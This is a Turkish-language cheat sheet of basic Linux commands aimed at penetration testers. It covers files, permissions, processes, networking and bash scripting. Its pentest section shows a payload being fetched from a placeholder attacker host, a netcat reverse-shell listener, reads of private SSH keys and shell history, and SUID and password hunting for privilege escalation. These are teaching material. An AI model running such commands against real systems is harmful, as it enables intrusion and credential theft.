# 🖥️ Temel Linux Komutları

> Penetrasyon testçisinin günlük kullandığı Linux komutları, dosya sistemi, süreç yönetimi, ağ komutları ve bash scripting temelleri.

---

## 📂 Dosya Sistemi Navigasyonu

```bash
# Bulunduğun dizini göster
pwd

# Dizin içeriğini listele
ls                    # Basit liste
ls -la                # Gizli dosyalar dahil, detaylı
ls -lh                # İnsan okunabilir boyut
ls -lt                # Tarihe göre sırala (en yeni üstte)

# Dizin değiştir
cd /etc               # Mutlak yol
cd ..                 # Üst dizine çık
cd ~                  # Home dizinine git
cd -                  # Önceki dizine dön

# Dizin oluştur / sil
mkdir hedef           # Dizin oluştur
mkdir -p a/b/c        # İç içe dizin oluştur
rmdir bos_dizin       # Boş dizin sil
rm -rf dizin          # Dizin ve içeriğini sil (dikkat!)
```

---

## 📄 Dosya İşlemleri

```bash
# Dosya oluştur / görüntüle
touch dosya.txt       # Boş dosya oluştur
cat dosya.txt         # İçeriği göster
less dosya.txt        # Sayfa sayfa göster (q ile çık)
head -20 dosya.txt    # İlk 20 satır
tail -20 dosya.txt    # Son 20 satır
tail -f log.txt       # Canlı log takibi

# Kopyala / taşı / sil
cp kaynak.txt hedef.txt
cp -r klasor/ yedek/
mv eski.txt yeni.txt
mv dosya.txt /tmp/
rm dosya.txt
rm -rf klasor/

# Dosya arama
find / -name "passwd" 2>/dev/null
find /home -type f -name "*.txt"
find / -perm /4000 2>/dev/null          # SUID dosyalar (privesc!)
find / -mtime -1 -type f 2>/dev/null    # Son 24 saatte değişen

# İçerik arama
grep "root" /etc/passwd
grep -r "password" /var/www/ 2>/dev/null
grep -i "admin" config.txt              # Büyük/küçük harf duyarsız
grep -n "error" log.txt                 # Satır numarasıyla
grep -v "^#" /etc/ssh/sshd_config       # Yorum satırlarını hariç tut
```

---

## 🔑 İzinler ve Sahiplik

```bash
# İzin gösterimi
# -rwxr-xr-x  1  root  root  12345  Jun 15  dosya
#  │││││││││
#  │││││││└── Other: r-x (okuma+çalıştırma)
#  ││││└───── Group: r-x
#  │└──────── Owner: rwx (okuma+yazma+çalıştırma)
#  └───────── Dosya türü: - (dosya), d (dizin), l (link)

# İzin değiştir
chmod 755 script.sh          # rwxr-xr-x
chmod 644 dosya.txt          # rw-r--r--
chmod +x script.sh           # Çalıştırma izni ver
chmod -R 755 klasor/         # Özyinelemeli

# Sahiplik değiştir
chown root:root dosya.txt
chown kali:kali -R /home/kali/
chgrp www-data web/

# SUID / SGID / Sticky bit
chmod u+s program             # SUID
chmod g+s dizin               # SGID
chmod +t /tmp                 # Sticky bit

# Numara eşleşmeleri
# 4 = r (okuma)
# 2 = w (yazma)
# 1 = x (çalıştırma)
# 7 = rwx, 6 = rw-, 5 = r-x, 4 = r--
```

---

## 📊 Süreç Yönetimi

```bash
# Çalışan süreçler
ps aux                        # Tüm süreçler
ps aux | grep nginx           # Belirli süreci bul
top                           # Dinamik süreç izleme
htop                          # Renkli versiyon (daha iyi)

# Süreç öldürme
kill 1234                     # PID ile nazikçe
kill -9 1234                  # Zorla öldür (SIGKILL)
killall nginx                 # İsimle öldür
pkill -f "python3 server"     # Pattern ile

# Arka plana alma
komut &                       # Arka planda çalıştır
Ctrl+Z                        # Duraklat
bg                            # Arka planda devam
fg                            # Ön plana al
jobs                          # Arka plan işleri

# Zamanlama
sleep 5                       # 5 saniye bekle
nohup komut &                 # Terminal kapansa bile çalış
screen -S pentest             # Screen oturumu aç
tmux new -s pentest           # Tmux oturumu
```

---

## 🌐 Ağ Komutları

```bash
# Arayüz bilgisi
ip addr show                  # IP adresleri
ip link show                  # Ağ arayüzleri
ip route show                 # Routing tablosu
ifconfig                      # Eski yöntem

# Bağlantı testi
ping 8.8.8.8
ping -c 4 hedef.com           # 4 paket gönder
traceroute 8.8.8.8
mtr 8.8.8.8                   # Dinamik traceroute

# Port ve bağlantı durumu
ss -antp                      # Aktif TCP bağlantıları
ss -anup                      # Aktif UDP
netstat -antp                 # Eski yöntem
lsof -i :80                   # Port 80 kullanan süreç
lsof -i TCP                   # Tüm TCP bağlantıları

# DNS sorguları
nslookup google.com
dig google.com
dig google.com MX             # Mail kayıtları
dig @8.8.8.8 google.com      # Belirli DNS sunucusu
host google.com

# HTTP istekleri
curl http://hedef.com
curl -I http://hedef.com      # Sadece header
curl -X POST -d "user=admin&pass=123" http://hedef.com/login
wget http://hedef.com/dosya.zip
```

---

## 🔧 Sistem Bilgisi

```bash
# İşletim sistemi
uname -a                      # Kernel bilgisi
cat /etc/os-release           # Dağıtım bilgisi
lsb_release -a                # Detaylı sürüm

# Donanım
lscpu                         # CPU bilgisi
free -h                       # RAM kullanımı
df -h                         # Disk kullanımı
lsblk                         # Disk cihazları
lspci                         # PCI cihazlar
lsusb                         # USB cihazlar

# Oturum ve kullanıcı
whoami                        # Mevcut kullanıcı
id                            # UID, GID, gruplar
who                           # Oturum açmış kullanıcılar
last                          # Son girişler
w                             # Aktif kullanıcılar

# Servisler
systemctl status ssh
systemctl start apache2
systemctl stop apache2
systemctl enable postgresql
service --status-all
```

---

## 📝 Metin İşleme

```bash
# awk — Sütun bazlı işleme
cat /etc/passwd | awk -F: '{print $1}'       # Kullanıcı adları
awk '{print $1}' access.log | sort | uniq -c | sort -rn  # IP sayısı

# sed — Akış editörü
sed 's/eski/yeni/g' dosya.txt               # Değiştir
sed -n '10,20p' dosya.txt                   # 10-20. satırlar
sed '/^#/d' config.txt                      # Yorum satırlarını sil

# cut — Sütun kesme
cut -d: -f1 /etc/passwd                     # : ile ayır, 1. alan
cut -c1-10 dosya.txt                        # İlk 10 karakter

# sort / uniq
sort dosya.txt
sort -u dosya.txt                           # Benzersiz
sort -n sayilar.txt                         # Nümerik
cat ips.txt | sort | uniq -c | sort -rn    # Frekans sayısı

# wc — Sayma
wc -l dosya.txt                             # Satır sayısı
wc -w dosya.txt                             # Kelime sayısı
```

---

## 🔀 Pipe ve Yönlendirme

```bash
# Çıktı yönlendirme
komut > dosya.txt             # Üzerine yaz
komut >> dosya.txt            # Ekle
komut 2>/dev/null             # Hata mesajlarını gizle
komut 2>&1                    # Hatayı stdout'a yönlendir
komut &>/dev/null             # Her şeyi gizle

# Pipe (|) — Çıktıyı bir sonrakine gönder
ps aux | grep ssh
cat /etc/passwd | cut -d: -f1 | sort
nmap 192.168.1.0/24 | grep "open"

# tee — Hem dosyaya hem ekrana
nmap hedef.com | tee nmap_sonuc.txt

# xargs — Çıktıyı argüman olarak kullan
cat hosts.txt | xargs ping -c 1
find / -name "*.conf" | xargs grep -l "password"
```

---

## 🐚 Bash Scripting Temelleri

```bash
#!/bin/bash
# İlk satır: shebang

# Değişkenler
HEDEF="192.168.1.1"
PORT=80

# Kullanıcıdan girdi al
read -p "Hedef IP: " HEDEF
read -sp "Parola: " PAROLA    # -s = gizli

# Koşullar
if [ "$HEDEF" == "192.168.1.1" ]; then
    echo "Yerel ağ hedefi"
elif [ -z "$HEDEF" ]; then
    echo "Hedef boş!"
else
    echo "Dış hedef: $HEDEF"
fi

# Döngüler
for IP in 192.168.1.{1..254}; do
    ping -c 1 -W 1 $IP &>/dev/null && echo "$IP aktif"
done

while read LINE; do
    echo "İşleniyor: $LINE"
done < hosts.txt

# Fonksiyon
tarama() {
    local hedef=$1
    nmap -sV $hedef -oN "sonuc_$hedef.txt"
}
tarama "192.168.1.1"

# Çalıştır
chmod +x script.sh
./script.sh
```

---

## 🎯 Pentest İçin Kritik Komutlar

```bash
# Hedef hakkında hızlı bilgi
curl -s http://hedef/robots.txt
curl -s -I http://hedef               # Başlık bilgisi (Server, X-Powered-By)

# Dosya transferi
# Python HTTP sunucu (payload indirmek için)
python3 -m http.server 8080
# Hedeften indir:
wget http://SALDIRGAN_IP:8080/payload.sh

# Netcat
nc -lvnp 4444                         # Dinle (reverse shell için)
nc hedef.com 80                       # Bağlan
nc -w 3 hedef.com 80 < istek.txt     # Dosya gönder

# Base64 encode/decode
echo "merhaba" | base64
echo "bWVyaGFiYQo=" | base64 -d

# Gizli dosyalar
ls -la /home/kali/
cat ~/.bash_history
cat ~/.ssh/id_rsa                      # Özel SSH anahtarı
```

---

## 🎯 Özet

```diff
+ find / -perm /4000 → SUID dosyalar (privilege escalation!)
+ grep -r "password" /var/www/ → Web dizininde parola ara
+ ss -antp → Açık portlar ve bağlantılar
+ python3 -m http.server 8080 → Hızlı dosya paylaşımı
+ nc -lvnp 4444 → Reverse shell dinleyici
+ | tee dosya.txt → Çıktıyı hem ekran hem dosyaya yaz
+ 2>/dev/null → Hata mesajlarını gizle (temiz çıktı)
+ chmod +x && ./script.sh → Script çalıştırma
```
